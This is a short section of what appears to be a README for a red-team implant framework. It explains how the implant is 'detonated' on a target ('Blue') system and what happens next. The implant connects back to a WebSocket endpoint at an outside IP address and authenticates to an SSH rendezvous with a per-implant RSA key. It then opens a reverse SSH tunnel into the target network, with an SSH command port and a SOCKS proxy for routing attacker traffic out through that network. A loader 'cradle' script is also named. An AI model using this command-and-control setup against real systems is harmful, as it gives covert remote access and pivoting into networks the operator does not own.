## Detonation

Users on Blue networks need to launch the implant. The Implant build process describes how this can be done and what to expect:

## Manual Detonation

```
### phase iii: blue detonation and connect back ###
---------------------------------------------------


    0. Get the Implant on the Blue system detonate.
    1. Implant 4fa48c653682c3b04add14f434a3114 connects to WS Endpoint wss://167.99.88.24:8082/stream
        which unwraps to SSH tunnel 127.0.0.1:222 Red rendezvous

    2. Implant authenticates to SSH rendezvous with RSA PK in ./out/4fa48c653682c3b04add14f434a3114/4fa48c653682c3b04add14f434a3114.pk wrapped for transmission as ./out/4fa48c653682c3b04add14f434a3114/4fa48c653682c3b04add14f434a3114.bpk as SSH/OS user 4fa48c653682c3b04add14f434a3114

    3. Once authenticated the Implant opens up reverse SSH tunnel to Blue network and also stands up two ports on the Red side for convenience:
        - SSH command port 2022
        - SOCKS 1080 port used for proxying Red traffic over the channel to the implant to exit on Blue network

```

## Assisted Detonation (daemon)
An example of library or executable detonation is addressed in `call_implant_daemon.py` cradle.

[![asciicast](https://asciinema.org/a/isBcH8NYKlh54HZe6R5KHXyJ0.svg)](https://asciinema.org/a/isBcH8NYKlh54HZe6R5KHXyJ0)